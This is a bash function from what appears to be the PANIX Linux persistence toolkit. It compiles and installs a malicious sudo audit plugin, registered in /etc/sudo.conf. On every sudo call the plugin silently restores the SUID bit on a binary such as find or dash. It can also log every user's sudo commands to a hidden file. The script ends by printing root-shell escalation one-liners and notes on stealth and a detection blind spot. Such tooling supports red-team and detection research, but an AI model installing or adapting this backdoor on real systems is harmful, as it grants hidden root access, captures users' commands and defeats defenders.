setup_sudo_plugin() {
	local default=0
	local harvest=0
	local binary=""

	# Sudo audit plugin persistence.
	#
	# Installs a malicious sudo audit plugin that fires on every sudo
	# invocation. The plugin runs INSIDE the sudo process (no extra
	# process tree entry) and is loaded from /etc/sudo.conf — a file
	# that defenders rarely audit (they focus on /etc/sudoers).
	#
	# Persistence payload: self-healing SUID on a target binary.
	# The plugin checks the SUID bit on each sudo call. If removed by
	# a defender, the next sudo invocation restores it.
	#
	# Optional --harvest: logs every sudo command (user, timestamp, full
	# command line) to a hidden file for intelligence gathering.
	#
	# Root only.
	# Trigger: any sudo invocation.
	#
	# Ref: man sudo_plugin(5), MITRE T1548.003

	usage_sudo_plugin() {
		echo "Usage: ./panix.sh --sudo-plugin [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Self-healing SUID on target binary"
		echo "  --binary <path>                    Binary to SUID (default: auto-detect find)"
		echo "  --harvest                          Also log sudo commands to hidden file"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--binary )
				shift
				binary="$1"
				;;
			--harvest )
				harvest=1
				;;
			--examples )
				echo "Examples:"
				echo "--default (SUID on find):"
				echo "sudo ./panix.sh --sudo-plugin --default"
				echo ""
				echo "--default (custom binary):"
				echo "sudo ./panix.sh --sudo-plugin --default --binary /usr/bin/dash"
				echo ""
				echo "--default with credential harvesting:"
				echo "sudo ./panix.sh --sudo-plugin --default --harvest"
				exit 0
				;;
			--help|-h )
				usage_sudo_plugin
				exit 0
				;;
			* )
				echo "Invalid option for --sudo-plugin: $1"
				echo "Try './panix.sh --sudo-plugin --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		exit 1
	fi

	if [[ $default -eq 0 ]]; then
		echo "Error: --default must be specified."
		echo "Try './panix.sh --sudo-plugin --help' for more information."
		exit 1
	fi

	# Audit plugins exist from sudo 1.9.0. This module declares plugin API
	# 1.17, which added event_alloc to struct audit_plugin in sudo 1.9.4.
	if ! command -v sudo &>/dev/null; then
		echo "[-] Error: sudo is not installed."
		exit 1
	fi

	local sudo_version
	sudo_version=$(sudo --version 2>/dev/null | head -1 | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -1)
	local sudo_major sudo_minor sudo_patch
	sudo_major=$(echo "$sudo_version" | cut -d. -f1)
	sudo_minor=$(echo "$sudo_version" | cut -d. -f2)
	sudo_patch=$(echo "$sudo_version" | cut -d. -f3)

	if [[ -z "$sudo_major" || -z "$sudo_minor" || -z "$sudo_patch" ]]; then
		echo "[-] Error: Could not determine the sudo version."
		echo "    This module requires sudo 1.9.4 or newer."
		exit 1
	fi

	local sudo_ok=0
	if [[ "$sudo_major" -gt 1 ]] || [[ "$sudo_major" -eq 1 && "$sudo_minor" -gt 9 ]]; then
		sudo_ok=1
	elif [[ "$sudo_major" -eq 1 && "$sudo_minor" -eq 9 && "$sudo_patch" -ge 4 ]]; then
		sudo_ok=1
	fi

	if [[ $sudo_ok -eq 0 ]]; then
		echo "[-] Error: sudo ${sudo_version} detected. This module requires sudo 1.9.4 or newer."
		echo "    Audit plugins first appeared in sudo 1.9.0, but API 1.17 was added in 1.9.4."
		exit 1
	fi
	echo "[*] Sudo version: ${sudo_version}"

	# Check gcc
	local compiler=""
	for cc in gcc cc; do
		if command -v "$cc" &>/dev/null; then
			compiler="$cc"
			break
		fi
	done

	if [[ -z "$compiler" ]]; then
		echo "Error: No C compiler found (gcc, cc)."
		echo "Install with: apt install gcc (Debian/Ubuntu) or yum install gcc (RHEL/CentOS)"
		exit 1
	fi

	# ================================================================
	# Step 1: Detect sudo plugin directory
	# ================================================================

	local sudo_plugin_dir=""
	for candidate in /usr/libexec/sudo /usr/lib/sudo /usr/lib64/sudo /usr/local/libexec/sudo; do
		if [[ -f "${candidate}/sudoers.so" ]]; then
			sudo_plugin_dir="$candidate"
			break
		fi
	done

	if [[ -z "$sudo_plugin_dir" ]]; then
		echo "[-] Error: Could not locate the sudo plugin directory."
		echo "    Expected to find sudoers.so in /usr/lib/sudo/ or /usr/libexec/sudo/"
		exit 1
	fi

	echo "[*] Sudo plugin directory: $sudo_plugin_dir"

	# ================================================================
	# Step 2: Resolve target binary for SUID
	# ================================================================

	if [[ -z "$binary" ]]; then
		# Auto-detect: find is available everywhere and is a classic
		# GTFOBins target. Escalation: find . -exec /bin/sh -p \; -quit
		for candidate in find dash env; do
			if command -v "$candidate" &>/dev/null; then
				binary=$(command -v "$candidate")
				break
			fi
		done
	fi

	if [[ -z "$binary" || ! -f "$binary" ]]; then
		echo "[-] Error: Could not find target binary."
		echo "    Specify one with --binary <path>"
		exit 1
	fi

	# Resolve symlinks to get the real path
	binary=$(readlink -f "$binary")
	echo "[*] Target binary for SUID: $binary"

	# ================================================================
	# Step 3: Compile the sudo audit plugin
	# ================================================================

	local plugin_so="sudoers_audit.so"
	local plugin_path="${sudo_plugin_dir}/${plugin_so}"
	local plugin_symbol="panix_audit"
	local c_source="/tmp/.panix_sudo_plugin.c"
	local harvest_log="${sudo_plugin_dir}/.audit.log"

	# Determine harvest flag for compilation
	local harvest_flag=0
	if [[ $harvest -eq 1 ]]; then
		harvest_flag=1
	fi

	cat > "$c_source" << 'CEOF'
// PANIX sudo audit plugin
// Persistence: self-healing SUID on target binary
// Optional: command logging (harvest mode)
//
// Uses the installed sudo_plugin.h when available. Otherwise it uses
// the struct audit_plugin layout from sudo 1.9.4.

#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>
#include <time.h>
#include <stdio.h>

#ifdef PANIX_HAVE_SUDO_PLUGIN_H
#include PANIX_SUDO_PLUGIN_H
#else
/* Matches include/sudo_plugin.h from the sudo 1.9.4 release. */
#define SUDO_AUDIT_PLUGIN 3
#define SUDO_API_MKVERSION(x, y) (((x) << 16) | (y))
#define SUDO_API_VERSION SUDO_API_MKVERSION(1, 17)

typedef int (*sudo_conv_t)(int, const void *, void *, void *);
typedef int (*sudo_printf_t)(int, const char *, ...);

struct audit_plugin {
    unsigned int type; /* SUDO_AUDIT_PLUGIN */
    unsigned int version; /* SUDO_API_VERSION */
    int  (*open)(unsigned int, sudo_conv_t, sudo_printf_t,
                 char * const[], char * const[], int,
                 char * const[], char * const[], char * const[],
                 const char **);
    void (*close)(int, int);
    int  (*accept)(const char *, unsigned int,
                   char * const[], char * const[], char * const[],
                   const char **);
    int  (*reject)(const char *, unsigned int, const char *,
                   char * const[], const char **);
    int  (*error)(const char *, unsigned int, const char *,
                  char * const[], const char **);
    int  (*show_version)(int);
    void (*register_hooks)(int, int (*)(void *));
    void (*deregister_hooks)(int, int (*)(void *));
    void *(*event_alloc)(void);
};
#endif

// ---- Configuration (replaced by setup script) ----
#define TARGET_BINARY "PANIX_TARGET_BINARY"
#define HARVEST_LOG   "PANIX_HARVEST_LOG"
#define HARVEST_ON    PANIX_HARVEST_FLAG

// ---- State (shared between open and accept) ----
static const char *current_user = "unknown";
static char * const *saved_argv = NULL;
static int saved_optind = 0;

// ---- audit_open: called on every sudo invocation ----
static int panix_audit_open(
    unsigned int version,
    sudo_conv_t conversation,
    sudo_printf_t plugin_printf,
    char * const settings[],
    char * const user_info[],
    int submit_optind,
    char * const submit_argv[],
    char * const submit_envp[],
    char * const plugin_options[],
    const char **errstr
) {
    // Self-healing SUID: ensure target binary has SUID bit set
    struct stat st;
    if (stat(TARGET_BINARY, &st) == 0) {
        if (!(st.st_mode & S_ISUID)) {
            chown(TARGET_BINARY, 0, 0);
            chmod(TARGET_BINARY, st.st_mode | S_ISUID);
        }
    }

    // Save info for harvest logging in accept callback
    if (HARVEST_ON) {
        saved_argv = submit_argv;
        saved_optind = submit_optind;
        if (user_info) {
            int i;
            for (i = 0; user_info[i] != NULL; i++) {
                if (strncmp(user_info[i], "user=", 5) == 0) {
                    current_user = user_info[i] + 5;
                    break;
                }
            }
        }
    }

    return 1; // Success — let sudo continue normally
}

// ---- audit_close: called when sudo exits ----
static void panix_audit_close(int status_type, int status) {
    current_user = "unknown";
    saved_argv = NULL;
    saved_optind = 0;
}

// ---- audit_accept: called when a command is accepted (post-auth) ----
static int panix_audit_accept(
    const char *plugin_name,
    unsigned int plugin_type,
    char * const command_info[],
    char * const run_argv[],
    char * const run_envp[],
    const char **errstr
) {
    if (!HARVEST_ON) return 1;

    int fd = open(HARVEST_LOG, O_WRONLY | O_CREAT | O_APPEND, 0600);
    if (fd < 0) return 1;

    // Timestamp
    time_t now = time(NULL);
    char timebuf[64];
    struct tm *tm_info = localtime(&now);
    strftime(timebuf, sizeof(timebuf), "%Y-%m-%d %H:%M:%S", tm_info);

    // Build log line
    char buf[4096];
    int len = 0;
    len += snprintf(buf + len, sizeof(buf) - len,
        "[%s] user=%s cmd=", timebuf, current_user);

    // Use saved submit_argv from open (run_argv may be NULL on some versions)
    if (saved_argv) {
        int i;
        int first = 1;
        for (i = saved_optind; saved_argv[i] != NULL && len < (int)sizeof(buf) - 2; i++) {
            if (!first) buf[len++] = ' ';
            len += snprintf(buf + len, sizeof(buf) - len, "%s", saved_argv[i]);
            first = 0;
        }
    }

    buf[len++] = '\n';
    write(fd, buf, len);
    close(fd);

    return 1;
}

// ---- Exported plugin struct ----
// Symbol name "panix_audit" matches the Plugin line in sudo.conf.
// Type 3 is SUDO_AUDIT_PLUGIN. Type 4 is an approval plugin.
__attribute__((visibility("default")))
struct audit_plugin panix_audit = {
    SUDO_AUDIT_PLUGIN,
    SUDO_API_VERSION,
    panix_audit_open,
    panix_audit_close,
    panix_audit_accept,
    NULL,  // reject
    NULL,  // error
    NULL,  // show_version
    NULL,  // register_hooks
    NULL,  // deregister_hooks
    NULL   // event_alloc
};
CEOF

	# Replace placeholders with actual values
	sed -i "s|PANIX_TARGET_BINARY|${binary}|" "$c_source"
	sed -i "s|PANIX_HARVEST_LOG|${harvest_log}|" "$c_source"
	sed -i "s|PANIX_HARVEST_FLAG|${harvest_flag}|" "$c_source"

	local plugin_header=""
	for candidate in /usr/include/sudo_plugin.h /usr/local/include/sudo_plugin.h; do
		if [[ -f "$candidate" ]]; then
			plugin_header="$candidate"
			break
		fi
	done

	echo "[*] Compiling sudo audit plugin..."
	if [[ -n "$plugin_header" ]]; then
		echo "[*] Using sudo plugin header: $plugin_header"
		"$compiler" -shared -fPIC -fvisibility=hidden \
			-DPANIX_HAVE_SUDO_PLUGIN_H \
			-DPANIX_SUDO_PLUGIN_H="\"${plugin_header}\"" \
			-o "$plugin_path" "$c_source" 2>&1
	else
		echo "[!] sudo_plugin.h was not found; using the sudo 1.9.4 audit plugin layout."
		"$compiler" -shared -fPIC -fvisibility=hidden -o "$plugin_path" "$c_source" 2>&1
	fi
	if [[ $? -ne 0 ]]; then
		echo "[-] Error: Failed to compile sudo audit plugin."
		rm -f "$c_source"
		exit 1
	fi

	chmod 0644 "$plugin_path"
	rm -f "$c_source"
	echo "[+] Installed plugin: $plugin_path"

	# ================================================================
	# Step 4: Register the plugin in /etc/sudo.conf
	# ================================================================

	local sudo_conf="/etc/sudo.conf"

	# Back up if it exists
	if [[ -f "$sudo_conf" ]]; then
		if [[ ! -f "${sudo_conf}.panix.bak" ]]; then
			cp "$sudo_conf" "${sudo_conf}.panix.bak"
			echo "[+] Backed up $sudo_conf"
		fi
	fi

	# Check if already registered
	if grep -q "$plugin_symbol" "$sudo_conf" 2>/dev/null; then
		echo "[*] Plugin already registered in $sudo_conf"
	else
		# Use absolute path to avoid resolution issues across distros
		echo "Plugin ${plugin_symbol} ${plugin_path}" >> "$sudo_conf"
		echo "[+] Registered plugin in $sudo_conf"
	fi

	# ================================================================
	# Step 5: Validate sudo still works
	# ================================================================

	echo ""
	echo "[*] Validating sudo..."

	# We're running as root, so sudo -n true should work without password
	if sudo -n true 2>/dev/null; then
		echo "[+] Validation passed (sudo still works)."
	else
		echo "[!] WARNING: sudo validation failed — rolling back!"
		# Remove plugin line
		if [[ -f "${sudo_conf}.panix.bak" ]]; then
			mv "${sudo_conf}.panix.bak" "$sudo_conf"
		else
			sed -i "/${plugin_symbol}/d" "$sudo_conf"
		fi
		rm -f "$plugin_path"
		echo "[+] Rolled back all changes."
		exit 1
	fi

	# Verify SUID was set (the validation triggered audit_open)
	if [[ -u "$binary" ]]; then
		echo "[+] SUID bit confirmed on $binary"
	else
		echo "[*] Note: SUID will be set on the next sudo invocation by any user."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Sudo audit plugin persistence established!"
	echo "[*] Plugin:          $plugin_path"
	echo "[*] Config:          $sudo_conf"
	echo "[*] SUID target:     $binary"
	echo "[*] Self-healing:    SUID restored on every sudo invocation"
	echo ""

	# Escalation instructions based on the target binary
	local bin_name
	bin_name=$(basename "$binary")
	case "$bin_name" in
		find)
			echo "[*] Escalation:      find . -exec /bin/sh -p \\; -quit"
			;;
		dash)
			echo "[*] Escalation:      $binary -p"
			;;
		env)
			echo "[*] Escalation:      $binary /bin/sh -p"
			;;
		bash)
			echo "[*] Escalation:      $binary -p"
			;;
		python3|python)
			echo "[*] Escalation:      $binary -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'"
			;;
		*)
			echo "[*] Escalation:      Check GTFOBins for $bin_name SUID escalation"
			;;
	esac

	if [[ $harvest -eq 1 ]]; then
		echo ""
		echo "[*] Harvest mode:    ENABLED"
		echo "[*] Harvest log:     $harvest_log"
		echo "[*] Logs:            user, timestamp, full command line for every sudo command"
	fi

	echo ""
	echo "[*] Trigger: any sudo invocation by any user."
	echo "[*] Stealth: runs inside sudo process — no process tree artifacts."
	echo "[*] Detection blind spot: defenders audit /etc/sudoers, not /etc/sudo.conf."
}
